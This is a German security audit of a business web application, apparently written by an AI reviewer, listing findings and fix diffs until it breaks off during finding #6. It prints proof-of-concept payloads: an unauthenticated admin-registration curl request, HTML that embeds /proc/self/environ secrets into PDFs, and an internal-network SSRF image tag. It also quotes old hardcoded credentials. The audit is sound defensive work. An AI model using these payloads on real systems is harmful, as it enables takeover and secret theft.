# AUDIT.md — Security- und Code-Review „Business Central / Wawi"

Stand: 2026-09-09 · Branch `claude/web-app-security-audit-122682` · Commit-Basis `85602b1a`
Reviewer: Claude (Senior-Review + Security-Audit), **kein Code geändert**.

> **Es gibt einen zweiten Durchgang.** Am 2026-09-16 wurde geprüft, ob die 48
> Fixes dieses Dokuments halten, und erneut gesucht. Ergebnis: die Fixes halten
> (Nachweistabelle dort), dazu **79 neue Befunde ab #60**. Sie stehen am Ende
> dieser Datei unter „Zweiter Durchgang — 2026-09-16"; die schwersten betreffen
> Vorkasse-Felder ohne Sperre, Datenverlust beim Speichern einer Bestellung und
> doppelte Ausgangsrechnungen.
>
> **Nachprüfung am 2026-09-24** gegen `fb3b003b`: von den 79 sind 76 weiterhin
> offen, zwei behoben, einer teilweise. Dazu zwei neue Befunde **#139** und
> **#140** aus den seither hinzugekommenen Commits.
>
> **Stand der Umsetzung am 2026-09-25** (Branch
> `claude/security-audit-web-app-2c5c93`, noch nicht gepusht):
>
> - Von den 82 Befunden des zweiten Durchgangs (#60 – #141, #141 neu beim
>   Umsetzen) sind **81 im Code erledigt**, jeder mit eigenem Commit und Test.
>   Belegt ist das zeilenweise in „Stand der Umsetzung (zweiter Durchgang)“ am
>   Ende dieser Datei.
> - Offen ist allein **#136** (Verschlüsselung der Volumes auf dem Server),
>   eine Entscheidung des Betreibers.
> - Aus dem ersten Durchgang bleibt **#58** (Wechsel auf Vite) bewusst vertagt.
> - Was vor und nach dem Ausrollen **auf dem Server** zu tun ist, steht
>   gesammelt unter „Offen beim Betreiber“ direkt vor dieser Tabelle.

## Kontext (aus den Antworten des Betreibers)

- Nutzer sind ausschließlich Mitarbeiter der Kundenfirma (Rollen `admin`/`employee`).
- Ein **Dev-Stack läuft unter öffentlicher Domain** auf einem Linux-Server (Docker,
  `docker-compose.server.yml`), aktuell mit Mock-Daten, später produktiv.
- Der in der Git-Historie liegende Resend-Key wird vermutlich noch verwendet
  (interne Testmails). Ob das dort liegende JWT-Secret im Einsatz ist, ist unbekannt.
- Repo ist privat, stammt aus der Emergent-Sandbox. Historie darf in Phase 3
  umgeschrieben werden.
- PostHog ist eine Altlast der Vorlage, nicht bewusst eingerichtet.
- Löschkonzept existiert nicht; DSGVO-Konformität ist für den Produktivbetrieb gewünscht.

## Methodik

Statische Analyse des gesamten Repos (Backend 309 Routen, Frontend, Deploy-Dateien,
Git-Historie), Stichproben durch Lesen der Fundstellen. Kein Test gegen ein laufendes
System, keine Exploit-Ausführung. Jeder Befund trägt eine Fundstelle; alles, was nur
vermutet wird, steht in Abschnitt „Zu prüfen — Annahmen".

Schwere-Skala: **kritisch** = ohne Login oder mit Standard-Login vollständige
Kompromittierung / Datenverlust · **hoch** = Missbrauch durch eingeloggten Nutzer mit
erheblicher Wirkung oder stille Datenkorruption · **mittel** = begrenzte Wirkung oder
Voraussetzungen nötig · **niedrig** = Hygiene, Härtung.
Aufwand: S = < 2 h · M = halber bis ganzer Tag · L = mehrere Tage.

---

## Zusammenfassung

Die Anwendung hat eine saubere Grundlage: bcrypt, PyJWT ohne Secret-Fallback,
Pydantic-Modelle, kein `eval`, DOMPurify an allen drei Stellen, AST-Evaluator statt
`eval`, keine statisch ausgelieferten Upload-Verzeichnisse, ZUGFeRD-XML über lxml,
Server-Stack mit Caddy und Mongo ohne Port. Die schweren Probleme liegen eine Ebene
darüber: **Wer darf was**, ist im Backend fast nicht modelliert, und **was rein darf**,
wird in den generischen `dict`-Endpunkten nicht geprüft.

Die sechs kritischen Befunde:

| # | Befund | Stelle |
|---|---|---|
| 1 | Offene Registrierung, Rolle `admin` vom Client wählbar | `backend/routes/auth.py:20` |
| 2 | Resend-Key und JWT-Secret in der Git-Historie, Make.com-Webhooks im Code | `git show 5b582401:backend/.env` |
| 3 | Berechtigungen (`can_*`) und `is_active` werden serverseitig nie geprüft | `backend/routes/helpers/auth.py:45` |
| 4 | Freies `$set` auf Rechnungen, Angebote, ABs (Mass Assignment) | `backend/routes/invoices.py:177` |
| 5 | WeasyPrint ohne `url_fetcher` + unescapte Kundendaten im PDF-HTML → Datei- und Netzzugriff aus dem PDF | `backend/services/pdf_service.py:1511` |
| 6 | Lagerentnahme ohne atomare Mengenprüfung → doppelte Auslieferung | `backend/services/logistics_service.py:881` |

Bei öffentlicher Domain ist #1 allein ein Totalverlust: Registrierung als Admin,
dann `POST /settings/reset-database`.

Gesamt: 59 Befunde — 6 kritisch, 21 hoch, 17 mittel, 15 niedrig. Davon sind 26 als
Quick Win (Aufwand S) umsetzbar.

### Stand der Umsetzung (2026-09-09)

| Befund | Status |
|---|---|
| #1 Offene Registrierung | **erledigt** — Admin-Gate, Rollen-Dropdown raus, `create_admin.py` |
| #5 WeasyPrint / Escaping | **erledigt** — Ressourcen-Filter an allen 5 Aufrufen, Nutzertexte escaped |
| #6 Lagerentnahme (Race) | **erledigt** — atomares `$inc` mit Mengenfilter, Split reserviert vor dem Anlegen |
| #7 Offenes Mail-Relay | **erledigt** — Freitext escaped, Anhänge begrenzt, Abweichungs-Mail an Beleg gebunden, Empfänger an Kunde/Lieferant des Belegs oder dessen Domain gebunden, jeder Versand steht im Protokoll |
| #8 Datei-Upload / Stored XSS | **erledigt** — Endung, Größe und Typ geprüft, Typ aus der Endung, Vorschau nur für PDF |
| #9 JWT im Query-String | **erledigt** — kurzlebige, pfadgebundene Download-Token; Access-Log aus |
| #11 Konfiguration ungeschützt | **erledigt** — Geschäftsregeln admin-only und typgeprüft, Mail-Anlagen inhaltlich geprüft |
| #12 Status-Automat Verkauf | **erledigt** — keine erneute Freigabe nach dem Bestellen, keine zweite Bestellung, kein Löschen mit Folgebelegen |
| #13 Status-Automat Rechnungen | **erledigt** — gebuchte Belege nicht mehr änderbar, kein Weg zurück aus `paid`/`storniert`, Storno und Gutschrift schließen sich aus, Vorkasse und Schlussrechnung nur einmal |
| #14 Wareneingang | **erledigt** — positionsweises Schreiben statt ganzem `items`-Array, kein Doppelversand an die Logistik, Kennzeichen erst nach dem Anlegen |
| #15 Sammelbelege | **erledigt** — Quellen werden erst atomar reserviert, dann entsteht der Sammelbeleg; Bedingung im Filter statt in einer vorgelagerten Prüfung |
| #16 Stille Fehler beim Mailversand | **erledigt** — 502 bzw. 503 statt HTTP 200 mit `success: false`; der Beleg wechselt den Status erst, wenn die Mail wirklich raus ist |
| #10 Destruktive Endpunkte | **erledigt** — größtenteils schon mit #3 (Router-Wächter leitet DELETE auf `can_delete_*` ab); der DATEV-Download verlangt jetzt `can_edit_accounting`, weil er schreibt |
| #22 Admin-Verwaltung | **erledigt** — der letzte aktive Admin lässt sich weder herabstufen noch deaktivieren noch löschen; eigener Name über `PATCH /users/me` statt über das Admin-only `PUT` |
| #25 Security-Header | **erledigt** — CSP, HSTS (nur über TLS), `Permissions-Policy`, `-Server`; Emergent-Reste aus `index.html` raus, damit `script-src 'self'` trägt |
| #27 Regex / ReDoS | **erledigt** — Suchbegriffe und Nummernkreis-Präfixe laufen durch `re.escape`, Längenlimit 100 Zeichen |
| #28 Nummernkreis → Dateipfad | **erledigt** — Präfixprüfung mit #11, dazu `sicherer_ausgabepfad` in `generate_pdf` als zweite Sperre |
| #29 Formel-Evaluator | **erledigt** — Exponent auf 16 und Formel auf 200 Zeichen begrenzt, `OverflowError` gefangen, Formeln werden beim Speichern probegerechnet |
| #30 Ordner | **erledigt** — die Zuordnung prüft die Sichtbarkeit (404 bei fremdem Privatordner), Admins dürfen fremde Ordner verwalten |
| #31 Skonto | **erledigt** — Skonto gehört zur einzelnen Zahlung (`betrag / (1 - satz)`), gedeckelt auf die offene Forderung |
| #40 Index-Fehler | **erledigt** — der Zähler-Index ist Startbedingung, der Lagerware-Index darf weiter weich scheitern |
| #44 Worker-Referenz | **erledigt** — `app.state.scheduler_task` hält den Task fest |
| #45 Content-Disposition | **erledigt** — der ASCII-Teil des Dateinamens wird bereinigt, `filename*=UTF-8''` bleibt |
| #47 Reset-Sammlung | **erledigt** — `number_counters` statt der nicht existierenden `counters`, und nur wenn alle Belege wirklich weg sind |
| #42 Nummer vor Validierung | **erledigt** — Angebots-, Projekt- und Rechnungsnummer kommen erst, wenn nichts mehr fachlich scheitern kann |
| #43 Null-Handling | **erledigt** — kein `KeyError`/`TypeError` mehr auf leeren Feldern; ein leerer Kunde bleibt bewusst erlaubt |
| #46 Fehlermeldungen | **erledigt** — mit #2 und #16 abgedeckt; zusätzlich der Make.com-Antwortbody gekürzt, ein Test hält es fest |
| #48 `sales_representative` | **geprüft, bewusst nicht entfernt** — das Feld wird in der Kundenmaske gepflegt und angezeigt; Löschen wäre Datenverlust (Begründung in `memory/PRD.md`). Seit 2026-09-25 (`a8dca830`) trägt es die ID des Handelsvertreters statt seines Namens, siehe zweiter Durchgang |
| #34 PDF-Reste | **erledigt** — `inline_pdf` löscht die Datei nach dem Ausliefern, die tote Datei-Variante der E-Rechnung und das persistente `pdf_temp`-Volume sind raus |
| #36 Frontend-Auth | **erledigt** — eine axios-Instanz statt zwei, 401 meldet ab und erklärt es auf der Anmeldeseite |
| #38 Lost Update (Ordner) | **erledigt** — `PATCH /sales-inquiries/{id}/folder` schickt nur den Ordner, kein stummer `catch` mehr im Frontend |
| #33 Verschluckte Fehler | **erledigt** — Auto-Rechnung meldet ihren Fehler in der Antwort, Listen loggen kaputte Dokumente, der Reset nennt nicht geleerte Sammlungen |
| #32 Insert-then-Update | **erledigt** für Storno und Schlussrechnung — erst das Original bedingt markieren, dann einfügen; die beiden Fälle in `purchase.py` tragen ihren Doppelschutz aus §5.5e (Begründung im PRD) |
| #26 Mongo-Operatoren | **erledigt** — `as_id()` an allen Endpunkten, die eine ID aus einem `dict`-Rumpf in eine Query geben |
| #20 Kappung | **erledigt** — `?q=`, `?skip=`, `?limit=` und die Header `X-Total-Count`/`X-Truncated`; die Oberfläche meldet eine gekürzte Liste |
| #17 Beträge | **erledigt** — Rechnung, Angebot und AB rechnen über `document_totals` bzw. `recalculate_totals(customer=…)`; die Bestellung bleibt bewusst beim Regelsatz (Lieferantenseite) |
| #39 Auskunft | **erledigt** — `GET /{kunden,lieferanten,users,commission-partners}/{id}/export` liefert die Art.-15-Auskunft als JSON; ein Sucher hält die Fundstellen-Tabelle gegen alle Sammlungen |
| #35 Datenminimierung | **erledigt** — am Beleg steht die Nutzer-ID, im Freitext der Name; `User.full_name` gibt es jetzt wirklich; `localStorage.user` trägt nur noch `id`/`role`/Name/`permissions`. Migration: `migrate_nutzer_ids` |
| #41 Gekappte Übersichten | **erledigt** — 13 Übersichten mit `?skip=`/`?limit=`/`?q=`/`?jahr=` und den Kopfzeilen; Summen und Arbeitslisten (Guthaben, Mahnwesen, Produktionsplan, Wareneingang, Pickliste) lesen vollständig |
| #37 Backups | **erledigt, soweit Code** — `deploy/backup.sh` (DB **und** beide Upload-Volumes, verschlüsselt, gegengelesen, rotierend, Off-Site) + `restore.sh` mit Probe-Modus + systemd-Timer; **offen beim Betreiber**: Passphrase auslagern, Probe einmal wirklich laufen lassen. `BACKUP_REMOTE` bleibt am 2026-09-10 **bewusst leer** — kein vergessener Punkt, sondern eine vertagte Entscheidung; bis dahin überlebt die Sicherung den Ausfall dieser Maschine nicht |
| #19 PostHog / Google Fonts | **erledigt** — entfernt, Inter lokal |
| #21 Dev-Compose | **erledigt** — Ports auf `127.0.0.1`, Secrets als Pflichtvariablen, `prod.yml` gelöscht |
| #18 Löschkonzept | **erledigt** — Löschen heißt pseudonymisieren: hängt kein Beleg daran, verschwindet der Satz ganz; sonst bleibt er gesperrt stehen, ohne Ansprechpartner, Adressen und Notizen. Firmenname und Rechnungsanschrift bleiben (Pflichtangabe, Art. 17 Abs. 3 b). Am Beleg gehen `contact_person`, `contacts` und `internal_notes`; Kontakthistorie und Druckdaten ganz. Der Mitarbeiter wird **nie** gelöscht — sein Satz löst `created_by` auf. Dazu die Reset-Sperre für gebuchte Belege |
| #2 Secrets | **erledigt, soweit hier möglich** — Resend-Key rotiert, Webhook-URLs aus Code und Bundle, Werte auch aus `AUDIT.md` und zwei Testdateien geschwärzt. Die Historie steckte **nur** in `main-emergent` (unabhängige Alt-Historie, kein gemeinsamer Vorfahr mit `main`); der Branch ist am 2026-09-10 gelöscht, `main` war nie betroffen. Beide Make.com-Webhooks sind am **2026-09-10 neu erzeugt** und in `server.env` eingetragen. Damit ist von diesem Befund nichts mehr scharf: Resend-Key rotiert, JWT-Secret beim Neuaufbau des Servers neu, Webhooks neu, Historie bereinigt |
| #3 Berechtigungen serverseitig | **erledigt** — Router-Wächter, `is_active`, Passwortwechsel, Migration |
| #4 Mass Assignment | **erledigt** — Feldfilter auf Rechnung, Angebot, AB, Produkteinstellungen, Variante |
| #23 Brute Force | **erledigt** — Login gebremst, Zeitorakel geschlossen, `is_active` beim Login |
| #24 CORS | **erledigt** — `CORS_ORIGINS` wird gelesen, Methoden und Header eingeschränkt |
| #58 Frontend-Toolchain | **teilweise** — `eslint` auf 9.39.5 (räumt `@eslint/plugin-kit` 0.2.8 → 0.4.1, die einzigen zwei **direkten** Findings). Die übrigen 36 hängen unter `react-scripts 5.0.1` und gehen nur mit dem Wechsel auf Vite weg — **bewusst vertagt**, das ist ein Eingriff in jede Build-Konfiguration. Nichts davon liegt im Browser-Bundle |
| #59 Basis-Images | **erledigt** — Build-Stage auf `node:22-alpine`, Datenbank auf `mongo:8.0` (mit Treiber-Sprung auf `motor 3.7.1`/`pymongo 4.18.0`, ohne den 8.0 nicht gestützt wäre) und dem FCV-Ablauf in README 8d; `--pull` als Quartalsempfehlung. **Bewusst offen**: Digest-Pins — sie frören auch Sicherheitsupdates ein, `--pull` ist hier das bessere Mittel |
| — | **Kein Befund ist mehr unerfasst.** Alle 48 nummerierten Befunde stehen oben; was nicht als „erledigt“ gekennzeichnet ist, trägt seinen Grund in der eigenen Zeile |

Die Fundstellen unten beschreiben weiterhin den **Ausgangszustand**; was daraus
geworden ist, steht je Fix in `memory/PRD.md`.

---

## A) Befunde

### #1 | kritisch | Authentifizierung | `backend/routes/auth.py:20-59`, `backend/models/user.py:62`, `frontend/src/components/LoginForm.js:129-145`

**Problem:** `POST /api/auth/register` ist ohne Login erreichbar und übernimmt `role`
aus dem Request. Das Login-Formular zeigt sogar ein Dropdown „Administrator". Kein
Einladungsmechanismus, kein Erst-Admin-Bootstrap, keine Passwortregel (`password: str`,
leer erlaubt), und „Email already registered" (Z. 28) ist ein Enumerations-Orakel.

**Risiko:** Jeder, der die Domain kennt, wird mit einem Request Vollbadmin:

```bash
curl -X POST https://<domain>/api/auth/register -H 'Content-Type: application/json' \
  -d '{"email":"x@y.de","password":"a","role":"admin"}'
```

Danach stehen alle Kundendaten, Rechnungen, der DATEV-Export, der E-Mail-Versand im
Firmennamen und `reset-database` offen.

**Fix:** Registrierung nur durch Admins; Rolle nie vom Client; Bootstrap für den ersten
Admin über Umgebungsvariable oder CLI-Skript; Mindestlänge fürs Passwort.

```diff
--- a/backend/routes/auth.py
+++ b/backend/routes/auth.py
-@router.post("/auth/register", response_model=User)
-async def register(user_data: UserCreate):
-    """Register a new user"""
+@router.post("/auth/register", response_model=User)
+async def register(user_data: UserCreate, current_user: User = Depends(get_current_user)):
+    """Neuen Nutzer anlegen — nur Admins."""
+    if current_user.role != UserRole.ADMIN:
+        raise HTTPException(status_code=403, detail="Admin access required")
+    if len(user_data.password) < 12:
+        raise HTTPException(status_code=422, detail="Passwort muss mindestens 12 Zeichen haben")
     db = get_db()
```

```diff
--- a/frontend/src/components/LoginForm.js
+++ b/frontend/src/components/LoginForm.js
-              {!isLogin && (
-                <div className="form-group">
-                  <label htmlFor="role" className="form-label">Rolle</label>
-                  <select id="role" name="role" ...>
-                    <option value="employee">Mitarbeiter</option>
-                    <option value="admin">Administrator</option>
-                  </select>
-                </div>
-              )}
+              {/* Registrierung erfolgt über Einstellungen → Mitarbeiter (Admin) */}
```

Erst-Admin: Skript `backend/scripts/create_admin.py`, das E-Mail und Passwort aus
`ADMIN_EMAIL`/`ADMIN_PASSWORD` liest und nur anlegt, wenn `users` leer ist. Das
Formular für neue Mitarbeiter gibt es bereits in `EmployeesPage.js`.

**Aufwand:** S

---

### #2 | kritisch | Secrets | `git show 5b582401:backend/.env` (12 Commits), `backend/routes/helpers/logistics.py:11`, `frontend/src/components/purchase/inquiry/calcUtils.js:257`, `docker-compose.yml:13,45,48`, `mongodb/init/init-business-central.js:8-16`

**Problem:** `backend/.env` wurde in 12 Commits eingecheckt und ist in der Historie
abrufbar. Inhalt: `JWT_SECRET="business-central-secret-key-2024-production-change-this"`,
`RESEND_API_KEY="re_…"`, `SENDER_EMAIL`. Laut Betreiber ist der Resend-Key noch in
Benutzung. Zusätzlich stehen zwei Make.com-Webhook-URLs fest im Code, eine davon im
Frontend-Bundle (für jeden Browser lesbar), und der Dev-Compose enthält ein festes
Mongo-Passwort und JWT-Secret.

**Risiko:** Wer je Zugriff auf das Repo hatte (Emergent-Sandbox eingeschlossen), kann
Tokens für jeden Nutzer fälschen, sofern das alte Secret irgendwo läuft, und über Resend
Mails im Namen der Firma verschicken. Make.com-Webhook-URLs sind Bearer-Credentials:
Fremde können beliebige Szenarien-Läufe auslösen und das Kontingent aufbrauchen.

**Fix (Reihenfolge wichtig):**

1. Resend-Key im Resend-Dashboard **rotieren**, neuen Key nur in `deploy/server.env`.
2. JWT-Secret auf dem Server mit `openssl rand -hex 32` neu setzen (alle müssen sich neu anmelden).
3. Beide Make.com-Webhooks in Make neu erzeugen; Transport-URL nur noch aus
   `MAKE_TRANSPORT_WEBHOOK_URL`, Kalkulations-Webhook über einen Backend-Proxy statt aus dem Browser.
4. Historie bereinigen:

```bash
pip install git-filter-repo
git filter-repo --invert-paths --path backend/.env --path frontend/.env
git push --force --all && git push --force --tags
```

```diff
--- a/backend/routes/helpers/logistics.py
+++ b/backend/routes/helpers/logistics.py
-DEFAULT_TRANSPORT_WEBHOOK_URL = "https://hook.eu2.make.com/<webhook-token>"
-
 def get_transport_webhook_url() -> str:
-    return os.environ.get("MAKE_TRANSPORT_WEBHOOK_URL") or DEFAULT_TRANSPORT_WEBHOOK_URL
+    url = os.environ.get("MAKE_TRANSPORT_WEBHOOK_URL")
+    if not url:
+        raise RuntimeError("MAKE_TRANSPORT_WEBHOOK_URL ist nicht gesetzt")
+    return url
```

```diff
--- a/docker-compose.yml
+++ b/docker-compose.yml
     ports:
-      - "27017:27017"
+      - "127.0.0.1:27017:27017"
     environment:
       MONGO_INITDB_ROOT_USERNAME: admin
-      MONGO_INITDB_ROOT_PASSWORD: business_central_2024
+      MONGO_INITDB_ROOT_PASSWORD: ${MONGO_PASSWORD:?MONGO_PASSWORD fehlt}
 ...
-      - MONGO_URL=mongodb://admin:business_central_2024@mongodb:27017/business_central?authSource=admin
+      - MONGO_URL=mongodb://admin:${MONGO_PASSWORD}@mongodb:27017/business_central?authSource=admin
-      - JWT_SECRET=your-production-jwt-secret-change-this
+      - JWT_SECRET=${JWT_SECRET:?JWT_SECRET fehlt}
```

**Aufwand:** S (Rotation) + M (Historie, Webhook-Proxy)

---

### #3 | kritisch | Autorisierung | `backend/routes/helpers/auth.py:45-71`, `backend/models/user.py:12-56`, `backend/routes/auth.py:62-72`

**Problem:** Die 30 `can_view_*`/`can_edit_*`/`can_delete_*`-Flags werden in
`backend/routes/` an keiner Stelle gelesen (0 Treffer). Rollenprüfung gibt es als
Inline-`if` an 15 von 306 authentifizierten Routen. `is_active` wird weder beim Login
noch in `get_current_user` geprüft. Es gibt keinen Endpunkt zum Passwortwechsel
(`UserUpdate` ohne Passwortfeld; `ProfilePage.js:47-50` zeigt einen Toast ohne Request).

**Risiko:** Ein „deaktivierter" oder auf „nur Lesen" gesetzter Mitarbeiter hat weiter
vollen Schreibzugriff auf ~290 Endpunkte, inklusive Storno, Löschen von Angeboten,
Lagerbestand und Eingangsrechnungen. Ein kompromittiertes Passwort lässt sich nur durch
Löschen des Nutzers sperren.

**Fix:** Zentrale Dependency-Fabrik, `is_active` in `get_current_user`, Endpunkt für
Passwortwechsel. Danach jede Route mit der passenden Berechtigung versehen (das ist der
L-Teil; die Zuordnung Router → Modul ist eindeutig: sales → `sales`, purchase →
`purchase`, customers/suppliers/articles → `master_data`, logistics/warehouse →
`logistics`/`stock`, invoices/datev → `accounting`, settings → `settings`).

```diff
--- a/backend/routes/helpers/auth.py
+++ b/backend/routes/helpers/auth.py
     user = await get_db().users.find_one({"id": user_id})
     if user is None:
         raise HTTPException(status_code=401, detail="User not found")
+    if user.get("is_active") is False:
+        raise HTTPException(status_code=401, detail="Account deactivated")
     return User(**user)
+
+
+def require_admin(current_user: User = Depends(get_current_user)) -> User:
+    if current_user.role != UserRole.ADMIN:
+        raise HTTPException(status_code=403, detail="Admin access required")
+    return current_user
+
+
+def require_permission(flag: str):
+    """Dependency: Admin immer, sonst muss `permissions.<flag>` gesetzt sein."""
+    async def _dep(current_user: User = Depends(get_current_user)) -> User:
+        if current_user.role == UserRole.ADMIN:
+            return current_user
+        perms = current_user.permissions
+        if perms is None or not getattr(perms, flag, False):
+            raise HTTPException(status_code=403, detail=f"Berechtigung fehlt: {flag}")
+        return current_user
+    return _dep
```

Beispiel-Anwendung:

```diff
-@router.delete("/sales-quotes/{quote_id}")
-async def delete_sales_quote(quote_id: str, current_user: User = Depends(get_current_user)):
+@router.delete("/sales-quotes/{quote_id}")
+async def delete_sales_quote(quote_id: str, current_user: User = Depends(require_permission("can_delete_sales"))):
```

```diff
--- a/backend/routes/auth.py
+++ b/backend/routes/auth.py
+class PasswordChange(BaseModel):
+    current_password: str
+    new_password: str
+
+@router.post("/auth/change-password")
+async def change_password(data: PasswordChange, current_user: User = Depends(get_current_user)):
+    db = get_db()
+    user = await db.users.find_one({"id": current_user.id})
+    if not verify_password(data.current_password, user["password_hash"]):
+        raise HTTPException(status_code=400, detail="Aktuelles Passwort falsch")
+    if len(data.new_password) < 12:
+        raise HTTPException(status_code=422, detail="Mindestens 12 Zeichen")
+    await db.users.update_one({"id": current_user.id},
+        {"$set": {"password_hash": hash_password(data.new_password), "password_changed_at": datetime.now(timezone.utc)}})
+    return {"message": "Passwort geändert"}
```

Und beim Login `if not user or user.get("is_active") is False or not verify_password(...)`.

**Aufwand:** S (Kern) + L (alle Routen zuordnen)

---

### #4 | kritisch | Input-Validierung / Mass Assignment | `backend/routes/invoices.py:177-190`, `backend/routes/sales.py:912-929`, `backend/routes/sales.py:1167-1206`, `backend/routes/settings.py:510-528`, `backend/routes/settings.py:451-463`, `backend/routes/articles.py:288`

**Problem:** Body ist `dict` und wird 1:1 per `$set` geschrieben:

```python
async def update_invoice(invoice_id: str, invoice_data: dict, ...):
    ...
    await db.invoices.update_one({"id": invoice_id}, {"$set": invoice_data})
```

Überschreibbar sind damit `id`, `invoice_number`, `status` (auch `paid`, was den
Storno-Schutz in Z. 978 umgeht), `items`, `gross_total`, `customer_id`, `created_by`,
`datev_exported_at`, `is_storno`; beim Angebot `approved`, `selected_*`, `quote_number`,
`merged_into`. Auch `$`-Operatoren wären möglich (`{"$rename": ...}` wird von Mongo im
`$set`-Wert nicht ausgeführt, aber Keys mit Punkt schreiben verschachtelt).

**Risiko:** Jeder Mitarbeiter setzt eine Rechnung auf bezahlt, versteckt sie vor dem
DATEV-Export (`datev_exported_at` setzen) oder macht sie durch Ändern von `id`
unauffindbar. Ein Angebot lässt sich nachträglich „freigeben", ohne dass
`ApprovalModal` die Alternativen aufgelöst hat. Eine unvollständige Position lässt
`GET /sales-quotes/{id}` (`response_model=SalesQuote`) mit 500 abstürzen.

**Fix:** Pydantic-Update-Modelle mit expliziter Feldliste; System-Felder nie aus dem Body.

```diff
--- a/backend/routes/invoices.py
+++ b/backend/routes/invoices.py
+INVOICE_EDITABLE_FIELDS = {
+    "invoice_date", "due_date", "payment_terms", "notes", "delivery_terms",
+    "reference", "ordered_by", "items", "delivery_address_name", "delivery_address",
+}
+
 @router.put("/invoices/{invoice_id}")
 async def update_invoice(invoice_id: str, invoice_data: dict, current_user: User = Depends(get_current_user)):
     db = get_db()
     existing = await db.invoices.find_one({"id": invoice_id})
     if not existing:
         raise HTTPException(status_code=404, detail="Invoice not found")
+    if existing.get("status") in ("paid", "storniert") or existing.get("datev_exported_at"):
+        raise HTTPException(status_code=409, detail="Rechnung ist abgeschlossen oder exportiert und nicht mehr änderbar")
+    unknown = set(invoice_data) - INVOICE_EDITABLE_FIELDS
+    if unknown:
+        raise HTTPException(status_code=422, detail=f"Felder nicht änderbar: {sorted(unknown)}")
+    if "items" in invoice_data:
+        invoice_data["items"] = [InvoiceItem(**it).model_dump() for it in invoice_data["items"]]
     invoice_data["updated_at"] = datetime.now(timezone.utc)
```

Dasselbe Muster für `PUT /sales-quotes/{id}` (Whitelist ohne `approved`, `status`,
`quote_number`, `merged_*`, `selected_*`, `id`, `project_number`), für
`PUT /order-confirmations/{id}`, `PUT /settings/business-rules` (zusätzlich
`require_admin`, siehe #11) und `add-variant`.

**Aufwand:** M

---

### #5 | kritisch | Injection (HTML → PDF, LFI/SSRF) | `backend/services/pdf_service.py:1511,1516`, `backend/services/pdf_service.py:206-233`, `backend/services/pdf_service.py:684-716`, `backend/services/pdf_service.py:315-318`, `backend/services/pdf_service.py:465-529`, `backend/services/templates/invoice.py:19-47,85-103,253`, `backend/routes/logistics.py:176-186,200,1060-1105`, `backend/einvoice_generator.py:339`

**Problem:** Alle Beleg-PDFs entstehen aus f-string-HTML, in das Kundendaten ohne
Escaping eingesetzt werden (`name = company`, `f"<br>{postal_code} {city}"`, Artikelname,
Notizen, Lieferadresse, Material, Druckmotiv). Nur `template_values` laufen durch
`template_renderer._escape`. WeasyPrint wird ohne `url_fetcher` und ohne `base_url`
aufgerufen (im ganzen Backend kein Treffer für beide); der Standard-Fetcher öffnet
`file://` und `http(s)://`, und `<a rel="attachment" href="…">` hängt die Zieldatei als
PDF-Anhang ein.

**Risiko:** Ein Mitarbeiter (oder nach #1 jeder) legt einen Kunden mit Firmenname

```html
Musterfirma<a rel="attachment" href="file:///proc/self/environ">.</a>
```

an. Jedes Angebot oder jede Rechnung an diesen Kunden enthält als eingebettete Datei
`MONGO_URL` mit Passwort, `JWT_SECRET` und `RESEND_API_KEY`. `<img src="http://mongodb:27017/">`
erreicht das interne Compose-Netz. Mehrere Bilder mit 10-s-Timeout blockieren den
einzigen uvicorn-Worker. `<style>body{display:none}</style>` liefert leere Rechnungen.

**Fix:** (a) Restriktiver `url_fetcher`, der nur `data:`-URIs und eine Whitelist
lokaler Asset-Pfade erlaubt; (b) `html.escape` an allen Einsetzstellen — am saubersten
über eine Helferfunktion `esc()` in `pdf_service`, die bei jedem `{…}` verwendet wird,
oder Umstellung auf Jinja2 mit `autoescape=True`.

```diff
--- a/backend/services/pdf_service.py
+++ b/backend/services/pdf_service.py
+import html
+from weasyprint import default_url_fetcher
+
+def _restricted_url_fetcher(url, *args, **kwargs):
+    """Nur eingebettete Daten. Kein file://, kein http(s)://."""
+    if url.startswith("data:"):
+        return default_url_fetcher(url, *args, **kwargs)
+    raise ValueError(f"Externe Ressource im PDF blockiert: {url[:60]}")
+
+def esc(value) -> str:
+    return html.escape("" if value is None else str(value), quote=True)
 ...
     def generate_pdf(self, html_content: str, filename: str, output_dir: str = "/tmp/pdfs") -> str:
         Path(output_dir).mkdir(parents=True, exist_ok=True)
         pdf_path = Path(output_dir) / filename
-        weasyprint.HTML(string=html_content).write_pdf(str(pdf_path))
+        weasyprint.HTML(string=html_content, url_fetcher=_restricted_url_fetcher).write_pdf(str(pdf_path))
         return str(pdf_path)
 
     def generate_pdf_bytes(self, html_content: str) -> bytes:
-        return weasyprint.HTML(string=html_content).write_pdf()
+        return weasyprint.HTML(string=html_content, url_fetcher=_restricted_url_fetcher).write_pdf()
```

```diff
-        company = customer_data.get("company") or customer_data.get("company_name")
-        first_name = customer_data.get("first_name", "")
-        last_name = customer_data.get("last_name", "")
+        company = esc(customer_data.get("company") or customer_data.get("company_name"))
+        first_name = esc(customer_data.get("first_name", ""))
+        last_name = esc(customer_data.get("last_name", ""))
 ...
-        street = billing.get("street") or customer_data.get("street") or customer_data.get("address") or ""
-        postal_code = billing.get("postal_code") or customer_data.get("postal_code") or ""
-        city = billing.get("city") or customer_data.get("city") or ""
-        country = billing.get("country") or customer_data.get("country") or ""
+        street = esc(billing.get("street") or customer_data.get("street") or customer_data.get("address") or "")
+        postal_code = esc(billing.get("postal_code") or customer_data.get("postal_code") or "")
+        city = esc(billing.get("city") or customer_data.get("city") or "")
+        country = esc(billing.get("country") or customer_data.get("country") or "")
```

Gleiches für `einvoice_generator.py:339`, `routes/logistics.py:200,1105` (Pickliste,
Lieferschein) und die Rechnungs-Templates. Das Firmenlogo (`src="{company_logo}"`,
Z. 408) ist bereits eine `data:`-URI und bleibt erlaubt. Test: Kunde mit
`<img src="http://127.0.0.1:8001/health">` im Namen → PDF muss ohne Request rendern.

**Aufwand:** M

---

### #6 | kritisch | Korrektheit / Race Condition | `backend/services/logistics_service.py:876-914` (`perform_lager_pick`), `backend/services/logistics_service.py:391-477` (`split_off_quantity`), `backend/routes/sales.py:1355-1441` (`pick-stock`)

**Problem:** Menge wird gelesen, in Python subtrahiert und **absolut** zurückgeschrieben:

```python
avail = int(src.get("quantity_production") or 0)
take = min(avail, remaining)
new_avail = avail - take
upd["quantity_production"] = new_avail
await db.packing_items.update_one({"id": src["id"]}, {"$set": upd, ...})
```

Kein Filter auf den gelesenen Stand, kein `$inc`, keine Transaktion. `pick-stock` liest
`open_qty` aus einer AB-Kopie, die beim zweiten Klick veraltet ist.

**Risiko:** Los mit 10.000 Stück; zwei Nutzer lagern gleichzeitig je 8.000 aus. Beide
